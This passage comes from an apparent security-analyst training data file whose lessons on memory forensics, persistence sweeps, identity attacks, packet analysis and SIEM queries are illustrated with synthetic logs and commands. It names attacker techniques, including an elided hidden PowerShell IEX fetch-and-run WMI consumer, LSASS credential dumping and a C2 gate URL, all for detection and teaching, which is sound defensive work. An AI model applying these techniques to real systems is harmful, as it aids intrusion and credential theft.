        content: `IMAGE: corp-wks-0142-mem.lime (4.1 GB, acquired 09:34,
BEFORE isolation completed at 09:36 — per runbook order)

TRIAGE SEQUENCE (commands and findings, synthetic):
1. windows.pstree
   -> excel.exe -> powershell.exe chain visible (matches Sysmon)
   -> PLUS: rundll32.exe with NO parent visible in EDR view
      (parent PID points to a terminated process) — follow-up.
2. windows.netscan
   -> established: 10.10.24.31:49152 -> 203.0.113.99:443
      (the C2, process: that rundll32)
   -> listening: 0.0.0.0:4445 — nothing in EDR listening view
      (inbound channel? attacker stage-2 listener)
3. windows.cmdline
   -> rundll32.exe "C:\\Users\\Public\\s3.dll",StartW
      — DLL execution with exported start function
4. windows.dlllist (on the rundll32)
   -> s3.dll loaded from \\Users\\Public\\ (user-path DLL
      inside a system binary = injection/proxy load)
5. windows.handles / mutants
   -> named mutex "Global\\s3_inst_1" — single-instance guard,
      common malware fingerprint
6. windows.filescan + dumpfiles
   -> s3.dll extracted from memory (was deleted from disk
      post-load — unlinked but resident: memory recovered it)

ANSWERS PRODUCED: the hidden process, its DLL payload, the C2
confirmations, a listening port EDR missed, and a deleted-but-
recovered binary. None of these exist on disk anymore.`,
        fields: [
          { name: 'pstree with orphaned parents', meaning: 'process genealogy including pieces EDR cannot see — hiding techniques become visible shapes' },
          { name: 'netscan rows', meaning: 'live sockets tied to owning processes — the network truth at the moment of the snapshot' },
          { name: 'cmdline for rundll32', meaning: 'the load instruction: which DLL, which entry point — proxy execution in one line' },
          { name: 'dumpfiles recovery', meaning: 'memory as undelete: unlinked files remain resident and extractable' },
        ],
        proves: 'Why memory is the highest-value volatile evidence: running truth, network truth, and recovery of deleted artifacts',
        doesNotProve: 'Post-snapshot activity — memory is one instant; timeline continuity still needs logs and artifacts',
        correlateWith: ['Sysmon chains for the visible processes', 'flow logs for the C2 socket', 'the recovered s3.dll → sandbox/CTI'],
      },
      {
        label: 'Credentials in memory — the lateral-movement proof', source: 'Memory analysis finding (synthetic training data)',
        kind: 'forensic',
        content: `ANALYSIS: credential enumeration from LSASS context
  (windows.hashdump / lsass scan — authorized IR procedure,
  handled per evidence policy)

FINDING: LSASS on corp-wks-0142 (a workstation) holds valid
credential material for:
  - m.chen (local interactive user — expected)
  - CORP\\svc_backup (NEVER logged into this host per Security
    log review — 4624/4625 for svc_backup on this machine:
    zero events ever)
  - CORP\\j.moreau (helpdesk admin — also zero logon history
    on this host)

INTERPRETATION (written into the case):
Presence of credential material for accounts that never
authenticated here indicates credential THEFT elsewhere and
USE here (pass-the-hash style reuse) — or dumping via injected
code into a process holding them. Either way: two additional
compromised credentials (svc_backup, j.moreau) now in scope.
ACTIONS: both credentials rotated; sessions revoked; hunt for
their use across the estate started (scope expansion).`,
        fields: [
          { name: 'expected vs never-logged-in accounts', meaning: 'the interpretive core: LSASS naturally holds local logons; foreign material means theft-and-reuse or dumping' },
          { name: 'INTERPRETATION discipline', meaning: 'the finding states what the presence indicates with its two mechanisms, without overclaiming which' },
          { name: 'ACTIONS', meaning: 'credentials are burned the moment they are in attacker memory: rotation is not optional' },
        ],
        proves: 'Lateral movement / credential exposure established from memory alone — the pivot that expands incident scope',
        doesNotProve: 'Which theft mechanism occurred (PtH vs dump) — that needs the injection evidence; the rotation decision does not wait for it',
        correlateWith: ['4624 history for the named accounts across the estate', 'EDR process-access events on lsass.exe', 'domain admin tiering state'],
      },
    ],
    interview: [
      'When do you image memory relative to isolation, and why does order matter?',
      'What can memory tell you that disk, logs and artifacts cannot? Name three.',
      'LSASS holds credentials for accounts that never logged into the host. What does that mean and what do you do immediately?',
    ],
    refs: [
      { label: 'The Volatility 3 documentation and command reference (Volatility Foundation)', note: 'the tool set these triage sequences are built on' },
      { label: "HAL Pfeffer — 'Working with Volatility' / SANS FOR526 memory-forensics course literature", note: 'the practitioner-level methodology this lesson mirrors' },
    ],
    summary: {
      keyPoints: [
        'Memory is the only evidence layer holding running code, decrypted content, live sockets and stolen credentials simultaneously.',
        'Acquire before isolation where feasible; order of operations decides evidence survival.',
        'Triage sequence: pstree → netscan → cmdline → dlllist → handles → filescan/dumpfiles — each answers a case question.',
        'Foreign credentials in LSASS prove theft/reuse and expand scope immediately; handle dumps as skeleton-key evidence.',
      ],
      next: 'Next: persistence and suspicious execution — the full catalog of how attackers stay, and how to hunt each mechanism.',
    },
  },

  'l2-13': {
    intro: 'Persistence is the attacker\'s lease on your estate: the mechanism that re-executes their code after reboots, logons and cleanup. L2 must know the full catalog — not just the classic Run key — because sophisticated intrusions stack multiple mechanisms and removing only one produces the maddening "it came back" case. The on-shift problem: on a confirmed compromise, sweep EVERY persistence class systematically, and distinguish attacker persistence from the legitimate software that mimics it.',
    prereqs: ['l2-01'],
    baseline: [
      { context: 'Boot/logon autostart extensibility', normal: 'Installers and updaters writing Run keys, startup folders, approved browser extensions', suspicious: 'Autostart entries pointing to user-writable paths, unsigned binaries, or written by processes with no install lineage', note: 'The target of the entry matters more than the location: system path + signed + installer-parent = routine' },
      { context: 'Scheduled tasks and services', normal: 'Maintenance tasks with documented owners; services from system paths with proper recovery config', suspicious: 'Tasks triggering from Temp/AppData, running as SYSTEM from user paths, services with ImagePath quoting tricks (unquoted path hijacks)', note: '4698/4699/4702 and 7045/7040 are the event families; always read the full task XML/service config, not just the name' },
      { context: 'WMI, COM object and DLL hijack persistence', normal: 'WMI subscriptions used by enterprise software (rare, documentable); COM registrations stable for years', suspicious: 'NEW WMI event subscriptions; COM hijacks that shadow legitimate CLSIDs in HKCU over HKLM; DLL search-order planting in system folders', note: 'The quiet classes: they survive autoruns-style sweeps unless you look specifically — and they are exactly what "it came back" cases are made of' },
    ],
    evidence: [
      {
        label: 'The persistence sweep — a systematic audit of a compromised host', source: 'Case worklog (synthetic training data)',
        kind: 'other',
        content: `PERSISTENCE SWEEP: corp-wks-0142 (post-containment)
Method: autoruns-equivalent + event review + memory findings
Classes checked (in order), with findings:

[1] Run/RunOnce (HKCU+HKLM):  "OneDriveSync" -> %TEMP%\\s2.png
    ATTACKER (blocked at write time; verify removal)
[2] Startup folders:           clean
[3] Scheduled tasks:           "OneDriveHealth" task: trigger
    'on logon', action: rundll32 C:\\Users\\Public\\s3.dll,StartW
    ATTACKER — NEW finding (not previously known; created
    09:18 via schtasks.exe per Sysmon 1 + 4698)
[4] Services (7045 review):    none in window; none suspicious
[5] WMI subscriptions:         __EventFilter "SysHealthFilter"
    + CommandLineEventConsumer -> powershell -w hidden -c
    IEX(...)
    ATTACKER — NEW finding (the 'came back' mechanism: the
    first cleanup removed the Run key and the DLL, but this
    subscription re-staged both at next system event)
[6] COM hijacks (HKCU CLSID shadowing): clean
[7] DLL search order in system dirs: clean
[8] Browser extensions/add-ons: out of compromise scope

RESULT: THREE stacked mechanisms (Run key [blocked], task,
WMI). Removal plan must clear ALL THREE, then verify by reboot
test + 24h watch. Case note: the 09:31 isolation did NOT stop
the WMI subscription — it re-armed on the next service event.`,
        fields: [
          { name: '[1]-[8] class checklist', meaning: 'the systematic sweep: every persistence class explicitly checked, findings or clean — no skipping' },
          { name: 'the WMI finding', meaning: 'the re-arm mechanism that defeats partial cleanup — why "removed it twice" cases happen' },
          { name: 'removal plan + verify', meaning: 'clear all, then PROVE removal (reboot test + watch window) — trust but verify your own cleanup' },
        ],
        proves: 'The full-catalog discipline that turns "it came back" into "cleared, verified, done"',
        doesNotProve: 'That clean classes stay clean — new persistence can land any time the attacker retains access; the watch window covers exactly this',
        correlateWith: ['4698 task-creation events', 'Sysmon 19/20/21 (WMI activity, if configured)', 'the memory image (running mechanisms)'],
      },
      {
        label: 'The persistence event families, mapped', source: 'Windows event + Sysmon reference (synthetic training data)',
        kind: 'other',
        content: `MECHANISM              EVENT EVIDENCE                      FILE/REGISTRY EVIDENCE
Run/RunOnce            Sysmon 12/13 on Run key paths      the key + value
Startup folder         Sysmon 11 in Startup paths         the .lnk/.exe
Scheduled task         4698 create / 4699 delete          C:\\Windows\\System32\\Tasks\\*.xml
                       4702 update                        (full trigger+action XML)
Service install        7045 (name, ImagePath, account,    HKLM\\SYSTEM\\...\\Services\\<name>
                       start type)                        ImagePath + start type
Service config change  7040 (start type changed)          same key
WMI subscription       Sysmon 19/20/21 (WMI filter/       __EVENTFILTER,
                       consumer binding, if configured)    __COMMANDLINEEVENTCONSUMER,
                                                          __FILTERTOCONSUMERBINDING
COM hijack             Sysmon 12/13 on HKCU CLSID paths   HKCU\\...\\CLSID\\{...}\\InprocServer32
DLL search-order       Sysmon 11 in system directories    the planted DLL itself
Image hijack (IFEO)    Sysmon 12/13 on IFEO Debugger      HKLM\\...\\Image File Execution
                                                          Options\\<exe>\\Debugger

RULE OF PRACTICE: events tell you WHEN and WHO; the registry/
file state tells you WHAT and WHETHER IT IS STILL THERE.
Investigations need both — sweep the state, cite the events.`,
        fields: [
          { name: 'the two-column structure', meaning: 'event evidence (temporal, who) vs state evidence (current, what) — the pairing L2 works in' },
          { name: 'the XML task file', meaning: 'the richest persistence artifact: trigger, action, context, all in the file the scheduler reads' },
          { name: 'RULE OF PRACTICE', meaning: 'the closing discipline: temporal + state evidence together, or it is half a case' },
        ],
        proves: 'A reference map: persistence class → its event family → its state artifact',
        doesNotProve: 'Coverage completeness on hosts without Sysmon/audit settings — gaps here are coverage findings',
        correlateWith: ['Sysmon config (which of 19-21 are enabled)', 'audit policy for 4698-family', 'the autoruns-equivalent sweep output'],
      },
    ],
    interview: [
      'Name the persistence classes you sweep on a confirmed compromise, and the evidence pair for each.',
      'Why do "it came back" cases happen, and what does a correct removal plan include?',
      'What makes WMI-event persistence harder to catch than Run-key persistence?',
    ],
    refs: [
      { label: 'MITRE ATT&CK — Persistence tactic technique pages (Schedule Task/Job, Create or Modify System Process, Event Triggered Execution, Hijack Execution Flow)', note: 'the taxonomy with per-technique detection guidance' },
      { label: 'Sysinternals Autoruns for Windows (Microsoft Learn)', note: 'the reference tool whose output this sweep mirrors' },
    ],
    summary: {
      keyPoints: [
        'Sweep every persistence class systematically — attackers stack mechanisms; partial cleanup re-arms.',
        'Event evidence gives when/who; state evidence gives what/still-there; L2 needs both.',
        'WMI subscriptions and COM hijacks survive naive sweeps — the classic re-infection vectors.',
        'Verify your own cleanup: reboot test plus a watch window, because re-arming is a designed feature of stacked persistence.',
      ],
      next: 'Next: Linux and macOS investigation — the same depth on the other operating systems, where persistence lives in cron, systemd, launchd and dotfiles.',
    },
  },

  'l2-02': {
    intro: 'Linux and macOS servers run your applications, and intrusions there look different: no Sysmon, but a rich set of files and logs — auth, sudo, auditd, cron, systemd, launchd, and the dotfile forest. The on-shift problem: investigate a compromised Linux/macOS host using its native evidence, sweep its persistence classes, and know which artifacts to collect before rebuilding. This is the L2 mirror of the Windows deep-dives.',
    prereqs: ['l1-06', 'l2-12'],
    baseline: [
      { context: 'Linux log state on arrival', normal: 'auth.log, syslog/journald present and continuous; auditd configured on critical servers', suspicious: 'Rotated logs absent, journald volatile-only (default on some distros), auditd never configured — the honest gap statement before ANY conclusion', note: 'First action: inventory the evidence you actually have — many Linux cases start with "the logs you want never existed"' },
      { context: 'macOS persistence surface', normal: 'LaunchAgents/Daemons from identified vendors, approved profiles, standard login items', suspicious: 'User LaunchAgents in ~/Library with obfuscated script targets, hidden ~/.zshrc hooks, persistent AppleScript automation', note: 'macOS persistence lives in plist files — the label + Program + RunAtLoad keys are the whole story' },
      { context: 'Container adjacency', normal: 'Containers as immutable workloads with centralized logging', suspicious: 'Attackers using container escape/persistence tricks: hostPath mounts, privileged containers, /etc writes inside the host namespace', note: 'Server compromise often PIVOTS through container runtimes — check both sides of any docker/containerd presence' },
    ],
    evidence: [
      {
        label: 'The Linux evidence-collection kit, run in order', source: 'IR collection session (synthetic training data)',
        kind: 'linux',
        content: `# Order matters: volatile state first, then files.

# 1. LIVE STATE (before anything can change it)
ps auxwwf > /tmp/ps.out            # full process tree w/ args
ss -tupna > /tmp/ss.out            # sockets + owning processes
ls -la /proc/*/exe 2>/dev/null \\    # deleted-but-running
  > /tmp/procexe.out               # binaries (the unlinked trick)
cat /proc/net/tcp > /tmp/pn_tcp.out
w > /tmp/w.out; last -F > /tmp/last.out

# 2. LOG STATE (copy, never parse in place)
cp -a /var/log/auth.log /tmp/       # -a preserves timestamps
journalctl --since "-72h" > /tmp/journal.txt
cp -a /var/log/cron* /tmp/ 2>/dev/null
cat /etc/crontab /etc/cron.d/* > /tmp/crontabs.out
for u in $(cut -d: -f1 /etc/passwd); do
  crontab -l -u $u 2>/dev/null; done > /tmp/usercrontabs.out

# 3. PERSISTENCE-CRITICAL FILES
ls -la /etc/systemd/system/ /usr/lib/systemd/system/ > /tmp/units.out
find /etc /home /tmp -newermt "2026-03-12" -type f \\\\
  2>/dev/null | head -200 > /tmp/recent.out
cat /root/.ssh/authorized_keys /home/*/.ssh/authorized_keys \\\\
  2>/dev/null > /tmp/authkeys.out

# 4. KEY ARTIFACT CHECKS (deleted-but-running, classic Unix)
grep -l '(deleted)' /proc/*/maps 2>/dev/null   # memory-mapped
ls -la /dev/shm /var/tmp                        # attacker scratch`,
        fields: [
          { name: 'section 1 (live state)', meaning: 'processes, sockets, logons — the Unix memory-equivalent; changes every second' },
          { name: 'cp -a (archive mode)', meaning: 'preserves timestamps — the metadata IS evidence on Unix' },
          { name: '/proc/*/exe + (deleted) maps', meaning: 'the Unix undelete: running binaries whose files were unlinked stay in /proc' },
          { name: '/dev/shm /var/tmp check', meaning: 'world-writable scratch spaces where Unix attackers stage' },
        ],
        proves: 'A repeatable, ordered collection kit that preserves volatile state and timestamps',
        doesNotProve: 'Full forensic soundability — for court-grade work, image the disk; this is the IR triage tier',
        correlateWith: ['centralized logs (syslog/journal forwarded elsewhere)', 'auditd if configured', 'container runtime logs if present'],
      },
      {
        label: 'Linux persistence sweep — the classes and their files', source: 'Case worklog (synthetic training data)',
        kind: 'linux',
        content: `LINUX PERSISTENCE CLASSES (sweep checklist):

[1] cron: /etc/crontab, /etc/cron.d/*, per-user crontabs,
    /var/spool/cron/*  -> FINDING: /etc/cron.d/netdev-health
    runs /usr/local/bin/.h/check.sh as root every 15min;
    check.sh = reverse shell one-liner (established from
    file content; mtime Mar 12 21:58)
[2] systemd units: /etc/systemd/system/*.service+timer
    -> FINDING: netdev-monitor.timer -> .service running
    /usr/local/bin/.h/mon.bin (the "came back" mechanism
    after cron removal in first cleanup)
[3] shell init: /root/.bashrc, /home/*/.{bashrc,profile,zshrc}
    -> clean (no PROMPT_COMMAND / trap hooks)
[4] SSH keys: authorized_keys files
    -> FINDING: new key appended in /root/.ssh/authorized_keys
    (comment "ops-tmp", base64 comment decodes to attacker tag)
[5] /etc/ld.so.preload + custom libs in /usr/local/lib
    -> clean (the quietest hijack class — always check)
[6] user crontab via at: atq /var/spool/at
    -> clean
[7] rc.local / init.d legacy: -> clean

THREE mechanisms found (cron, systemd timer, ssh key) — the
removal plan clears all three and re-verifies by watching the
next timer cycle.`,
        fields: [
          { name: '[1]-[7] class list', meaning: 'the Unix persistence catalog — cron, systemd, shells, SSH keys, preload, at, legacy init' },
          { name: 'ld.so.preload check', meaning: 'the library-preload hijack: invisible in process lists, quiet as a shadow' },
          { name: 'THREE mechanisms finding', meaning: 'same stacking pattern as Windows: partial cleanup explains the re-infection history' },
        ],
        proves: 'The systematic sweep works identically in principle across operating systems — the catalog just changes',
        doesNotProve: 'Complete eradication until the watch window passes — verification is temporal, not instant',
        correlateWith: ['auth.log for the sessions that created these files', 'file mtimes vs intrusion timeline', 'the sshd log for the injected key\'s use'],
      },
    ],
    interview: [
      'Why does collection order matter on Unix, and what does cp -a preserve?',
      'Name the Linux persistence classes and the one that survives a cron-only cleanup.',
      'What is the /proc/*/exe deleted-binary trick, and why does it matter to IR?',
    ],
    refs: [
      { label: 'Linux man pages — crontab(5), systemd.unit(5), sshd(8) authorized_keys', note: 'the persistence surfaces, from the documentation of the systems themselves' },
      { label: 'Apple Platform Security Guide — launchd, LaunchAgents/Daemons and profiles (for macOS depth)', note: 'the authoritative macOS persistence model' },
    ],
    summary: {
      keyPoints: [
        'Unix evidence: live state (/proc), logs (auth/journal/audit), persistence files (cron/systemd/ssh/init).',
        'Deleted-but-running binaries live in /proc — the Unix undelete for live incidents.',
        'Persistence classes mirror Windows conceptually: sweep all, expect stacking, verify after cleanup.',
        'Timestamps are evidence: copy with -a, never parse in place.',
      ],
      next: 'Next: identity attacks at L2 depth — Kerberos tickets, token abuse, MFA bypass and OAuth — where the modern intrusion actually lives.',
    },
  },

  'l2-07': {
    intro: 'Modern intrusions are identity-first: attackers log in, they do not break in. Kerberos ticket abuse, token replay, MFA fatigue and OAuth consent form the L2 identity canon — and the evidence lives in domain controller logs, IdP sign-in records and token issuance trails. The on-shift problem: recognize each attack from its log signature, understand what the tokens actually authorize, and scope identity compromises that never touch an endpoint.',
    prereqs: ['l1-18', 'l2-12'],
    baseline: [
      { context: 'Kerberos ticket patterns (4768/4769)', normal: 'TGT per user per ~10h, TGS per service access, from the user\'s usual hosts', suspicious: 'TGS requests for admin-tier services from unusual hosts; one host requesting for many users; RC4/weak-encryption tickets where AES is standard', note: 'WHERE a ticket is used beats where it is requested — join 4769 with the service\'s logons to see the real position' },
      { context: 'OAuth app activity', normal: 'Consented apps from a managed catalog, stable permission sets, vendor-documented behavior', suspicious: 'New consent grants for mail-read + mail-send combinations, apps owned by no known tenant, consent granted right after a phishing click', note: 'OAuth grants persist AFTER password resets — the identity-compromise cleanup that misses app consent is incomplete by design' },
      { context: 'MFA-adjacent anomalies', normal: 'MFA satisfied by registered methods; new-device registration flows documented', suspicious: 'MFA method registrations immediately following suspicious sign-ins; legacy-auth bypasses; push-fatigue patterns preceding successes', note: 'The registration event is the persistence move: attacker adds THEIR method to the victim account' },
    ],
    evidence: [
      {
        label: 'Kerberoasting — the ticket-request shape', source: 'Domain controller Security log (synthetic training data)',
        kind: 'winevent',
        content: `# A burst of TGS requests (4769) from ONE workstation:

EventID: 4769 (x9 in 2 minutes, same source)
TimeCreated: 2026-03-14T22:04:11Z ... 22:06:02Z
ServiceName: MSSQLSvc/srv-fin-db-03.corp.example:1433
  (then: HTTP/web-legacy-02, HOST/corp-file-05, and 6 more
   SPNs — service accounts across the estate)
TargetUserName: (various service accounts)
ServiceSid: S-1-5-21-...-*
TicketEncryptionType: 0x17   (RC4-HMAC)
IpAddress: 10.10.24.31 (corp-wks-0142)
TicketOptions: 0x40810010
Status: 0x0 (success)

READING:
- ONE host requesting service tickets for MANY service
  accounts, RC4 encryption, rapid-fire: the Kerberoasting
  shape (offline cracking of service-account passwords from
  requested tickets).
- Legitimate pattern is the reverse: many hosts, the SPNs
  they actually use, AES (0x12) after modernization.
- Impact depends on the service-account PASSWORDS: strong,
  long passwords survive offline cracking; the case must
  flag which SPNs map to weak/legacy accounts.`,
        fields: [
          { name: 'many SPNs from one host', meaning: 'breadth: harvesting every service ticket the domain will hand this requester' },
          { name: '0x17 RC4-HMAC', meaning: 'weak encryption requested — the cracking-friendly choice; modern domains default to AES (0x12)' },
          { name: 'Status: 0x0', meaning: 'requests SUCCEED — any user can request any service ticket; that is the design being abused' },
          { name: 'the impact caveat', meaning: 'the attack only pays off against weak service-account passwords — impact assessment requires the account inventory' },
        ],
        proves: 'The Kerberoasting fingerprint and its impact dependency (password strength of the harvested accounts)',
        doesNotProve: 'That any password was actually cracked — offline cracking is invisible to the DC; the evidence of success appears later (use of those accounts)',
        correlateWith: ['service-account inventory (age, password policy)', '4768/4624 for the harvested accounts in the following days', 'password-audit findings for those accounts'],
      },
      {
        label: 'OAuth consent — the persistence that survives password resets', source: 'IdP audit log (synthetic training data)',
        kind: 'entra',
        content: `# Timeline of an identity compromise via phishing:

09:11:42  User j.abiodun clicks phishing link (proxy log)
09:12:29  Sign-in success j.abiodun from 203.0.113.201 (new IP,
          network unseen for this user)
09:44:02  Mail rule created: forward "Invoice" to external addr
10:31:17  OAuth2PermissionGrant: j.abiodun consented
          "Productivity Suite Pro" app:
          Scopes: Mail.Read, Mail.Send, offline_access
          App publisher: unknown tenant
          Consent type: user (no admin consent needed)
10:31:20  App begins Graph API access: GET /me/messages
          (continuous mailbox reading thereafter)

# AFTER password reset at 11:02 and session revocation:
11:05:00  App STILL reading mailbox — offline_access granted
          a refresh token; the app does not need the password.
# Full remediation requires: revoking the app consent/grant,
# not just the user credentials.`,
        fields: [
          { name: 'Scopes: Mail.Read + offline_access', meaning: 'read-everything plus a long-lived token: persistence independent of passwords' },
          { name: 'Consent type: user', meaning: 'no admin gate — user-consentable scopes are the attack surface this class relies on' },
          { name: '11:05 app still reading', meaning: 'the lesson in one line: password reset without consent revocation = incomplete cleanup' },
        ],
        proves: 'How OAuth consent creates durable access that credential rotation does not touch',
        doesNotProve: 'That the app is malicious on scopes alone — enrichment (publisher, first-seen, tenant) plus behavior decides; here both point the same way',
        correlateWith: ['the consent grant inventory for other users (campaign check)', 'the app\'s API access patterns', 'admin-consent policy configuration'],
      },
    ],
    interview: [
      'What is the Kerberoasting log signature, and why does impact depend on service-account password strength?',
      'Walk me through an OAuth-based persistence: what survives a password reset and why?',
      'Why is MFA-method registration right after a suspicious sign-in a red flag?',
    ],
    refs: [
      { label: 'RFC 4120 — Kerberos V5; Microsoft Kerberos documentation (Microsoft Learn)', note: 'ticket semantics and the Windows implementation details' },
      { label: 'RFC 6749 — OAuth 2.0 Authorization Framework (scope, refresh tokens)', note: 'what consented apps can actually do, and for how long' },
      { label: 'Microsoft — Microsoft identity platform and Graph API permission reference', note: 'the meaning of Mail.Read/offline_access-class scopes' },
    ],
    summary: {
      keyPoints: [
        'Identity-first intrusions: Kerberos ticket abuse (Kerberoasting: many-SPN/RC4/one-host), token replay, OAuth consent, MFA method hijacking.',
        'OAuth persistence survives credential rotation — remediation must revoke grants and app consents explicitly.',
        'MFA method registration following suspicious sign-ins is the attacker installing THEIR second factor.',
        'Ticket usage location beats ticket request location — join request events with service-side logons.',
      ],
      next: 'Next: network traffic analysis — pcap, Wireshark and Zeek — reading the actual conversations that logs summarize.',
    },
  },

  'l2-03': {
    intro: 'Logs summarize; the wire records. When you need the actual conversation — the exact HTTP request, the DNS payload, the TLS handshake — packet analysis is the discipline. The on-shift problem: capture or retrieve pcaps around an event, filter them down to the relevant conversations in Wireshark or Zeek, and extract facts (hosts, timing, payloads, patterns) that the higher-level logs never recorded. This lesson is the hands-on craft: filters, protocol dissection, and honest handling of encrypted traffic.',
    prereqs: ['l1-03', 'l1-04'],
    baseline: [
      { context: 'Capture availability', normal: 'Full capture at chokepoints with short retention (hours-days); Zeek logs everywhere, forever', suspicious: 'Expecting full pcap for a 3-week-old event — the retention reality means pcap answers RECENT questions only', note: 'Know the per-chokepoint retention before promising anyone packet-level answers' },
      { context: 'Wireshark filter discipline', normal: 'Display filters built from the investigation question (ip.addr, http.request, dns.qry.name contains)', suspicious: 'Manually scrolling raw captures; or capture filters so aggressive the needed conversations were never recorded', note: 'Write the filter from the question — and save the filters; the pcap session is part of the case record' },
      { context: 'Encrypted traffic expectations', normal: 'TLS everywhere: metadata (SNI, timing, sizes) visible, content not', suspicious: 'Expecting to "decrypt" enterprise TLS without the keys; missing ECH (Encrypted ClientHello) implications for SNI-based tools', note: 'TLS metadata is still evidence: SNI (when not encrypted), JA3-class fingerprints, byte-count asymmetry, timing — content is a separate authorization path (decrypted-egress infrastructure)' },
    ],
    evidence: [
      {
        label: 'The investigation-question-to-filter workflow', source: 'Wireshark session (synthetic training data)',
        kind: 'pcap',
        content: `CASE QUESTION: what did the beaconing host actually send
and receive in its 12-min cycles?

CAPTURE: core-chokepoint, 09:00-10:00 (retention: 72h)
FILTER SEQUENCE (each derived from the question):

STEP 1 — isolate the conversations:
  ip.addr == 10.10.24.31 && ip.addr == 203.0.113.99
  -> 47 TCP conversations (the 12-min cycle set + retries)

STEP 2 — TLS handshakes (what did they negotiate):
  tls.handshake.type == 1 && ip.addr == 203.0.113.99
  -> ClientHello records: SNI present? NO (ECH-shaped or
     no-name), offered ciphers match a common malware
     stack fingerprint (JA3-class match — see note)

STEP 3 — sizes and timing (the shape of the channel):
  Statistics -> Conversations (filtered): per-flow bytes
  -> request-side: 300-400 B per cycle (tiny check-ins)
  -> response-side: 0 B on idle cycles, 2-8 KB on some
     (command delivery pattern)

STEP 4 — the exception that matters:
  frame contains "HTTP" && ip.addr == 203.0.113.99
  -> ONE flow (09:47) carries cleartext HTTP: GET /gate.php
     id=H3x0R&v=2 HTTP/1.1 — a fallback channel when TLS
     failed once (retransmit pattern at 09:46).

FINDINGS: 47 TLS cycles (small-up, occasional-down) + one
cleartext fallback revealing the gate URL and bot-id format.
Content of TLS flows: not recoverable from this capture.`,
        fields: [
          { name: 'STEP-numbered filters', meaning: 'each filter derives from the question — the session is a chain, not a scroll' },
          { name: 'SNI present? NO', meaning: 'encrypted/no SNI: hostname-based controls had nothing to see — itself a finding' },
          { name: 'per-flow byte asymmetry', meaning: 'check-in-sized uploads, occasional command-sized downloads: the C2 shape in numbers' },
          { name: 'the cleartext exception', meaning: 'fallback channels leak: one HTTP flow gave up the gate URL and bot-id the TLS cycles hid' },
        ],
        proves: 'Packet-level answers logs cannot give: exact channel shape, negotiation details, and the fallback leak',
        doesNotProve: 'TLS payload content — no keys, no content; that is a decrypted-egress or endpoint question',
        correlateWith: ['Sysmon 3 events (process ↔ conversation join)', 'the gate URL as new IOC', 'JA3-class fingerprint vs malware family intel'],
      },
      {
        label: 'Zeek — the always-on packet analyst', source: 'Zeek logs (synthetic training data)',
        kind: 'zeek',
        content: `# Where pcap retention fails, Zeek logs persist. The same
# beaconing host, as Zeek sees it (conn.log excerpt):

#fields ts    id.orig_h    id.resp_h      id.resp_p  service  duration  orig_bytes  resp_bytes
09:14:38  10.10.24.31  203.0.113.99  443  ssl      0.8      342    0
09:26:44  10.10.24.31  203.0.113.99  443  ssl      0.9      351    0
09:38:49  10.10.24.31  203.0.113.99  443  ssl      0.7      338    0
09:50:55  10.10.24.31  203.0.113.99  443  ssl      0.8      349    2046
# (43 more, the same rhythm)

dns.log for the same window: NO queries for 203.0.113.99 —
raw-IP C2, no name resolution to catch.

http.log: the 09:47 fallback:
09:47:02  10.10.24.31 -> 203.0.113.99:80
  GET /gate.php?id=H3x0R&v=2  (user_agent: Mozilla/4.0)
  resp 200, 112 bytes

ANALYTICAL VALUE: conn.log + http.log answer the same case
questions as the pcap (rhythm, sizes, the fallback) at
one-hundredth the storage — which is why Zeek persists
where pcap cannot.`,
        fields: [
          { name: 'service column', meaning: 'Zeek\'s protocol identification from payload — not port-guessing' },
          { name: 'orig_bytes/resp_bytes columns', meaning: 'the C2 shape quantified per conversation, retained forever' },
          { name: 'dns.log absence finding', meaning: 'negative evidence recorded: raw-IP C2 has no DNS trail — hunts must not assume name resolution' },
          { name: 'http.log fallback row', meaning: 'the cleartext leak, already structured: URL, user-agent, sizes' },
        ],
        proves: 'Zeek as the persistent packet historian: the same facts, structurally, at storage scale',
        doesNotProve: 'Handshake-level detail (ciphers, extensions) — that depth is pcap-territory while the capture still exists',
        correlateWith: ['pcap for the still-retained window (deep detail)', 'flow telemetry for coverage', 'the extracted IOCs'],
      },
    ],
    interview: [
      'How do you go from an investigation question to a Wireshark filter sequence? Give a real example.',
      'What can Zeek logs tell you about a 3-week-old C2 that full pcap cannot, and why?',
      'What are your honest options when the traffic is TLS with no SNI?',
    ],
    refs: [
      { label: 'Wireshark User\'s Guide — display filters, statistics tools (wireshark.org docs)', note: 'the craft reference for filter and analysis tools' },
      { label: 'Zeek documentation — conn.log, dns.log, http.log field references', note: 'the always-on layer\'s schema' },
      { label: 'RFC 8446 — TLS 1.3 (what the handshake exposes and what it protects)', note: 'ground truth for TLS-visible metadata' },
    ],
    summary: {
      keyPoints: [
        'Filters derive from investigation questions; the session is a chain, saved as case record.',
        'Pcap = recent and deep; Zeek = persistent and structured; both beat logs for conversation truth.',
        'TLS metadata (timing, sizes, fingerprints, SNI-when-present) is evidence; content needs keys.',
        'Fallback channels leak: the one cleartext flow often gives up what the encrypted ones hide.',
      ],
      next: 'Next: KQL and SPL for investigators — the query patterns that carry multi-source L2 casework.',
    },
  },

  'l2-24': {
    intro: 'L1 search finds events; L2 queries build cases. The difference is multi-table joins, time-series reasoning, and patterns like stacking, sequencing and cohort comparison that turn scattered records into scope and narrative. The on-shift problem: express investigation logic — "first time each account logged in from a new country, then what did they touch" — fluently in SPL and KQL, in both languages, because estates run both.',
    prereqs: ['l1-19'],
    baseline: [
      { context: 'Query complexity per case', normal: 'Joins across 2-4 sources with explicit time bounds; results sanity-checked against known events', suspicious: 'Single-table searches then mental joins ("I compared them by eye") — unrepeatable and error-prone; or mega-queries no one can review', note: 'The middle path: named, staged queries — each step auditable, results checked, then composed' },
      { context: 'Cross-language parity', normal: 'The same investigation logic runs in SPL for one estate and KQL for another, adapted to schema differences', suspicious: 'Analysts who can only work one language, mentally blocked on half the estate', note: 'Learn the PATTERN first (dedup, first-seen, sequence, cohort), then the syntax in both languages' },
      { context: 'Performance discipline', normal: 'Time-bounded, field-projected, aggregation-first queries returning in seconds', suspicious: 'All-time joins with wildcards on the raw event; queries cancelled at 10 minutes "to try something else"', note: 'Query cost is real in licensed SIEMs — an inefficient habit is a budget problem, not just a speed problem' },
    ],
    evidence: [
      {
        label: 'The first-seen pattern — both languages', source: 'SIEM queries (synthetic training data)',
        kind: 'query',
        content: `# CASE QUESTION: which users signed in from a country never
# seen before for THEM, and what did they access afterward?

# SPL (Splunk):
index=signin earliest=-30d latest=now
| eval country=coalesce(country_s, Location.Country)
| stats min(_time) as first_seen, values(country) as countries,
        dc(country) as n_countries by user
| where n_countries > 1
| sort first_seen
# -> then join to activity:
| join user [search index=audit earliest=-30d
    | stats count by user, operation]
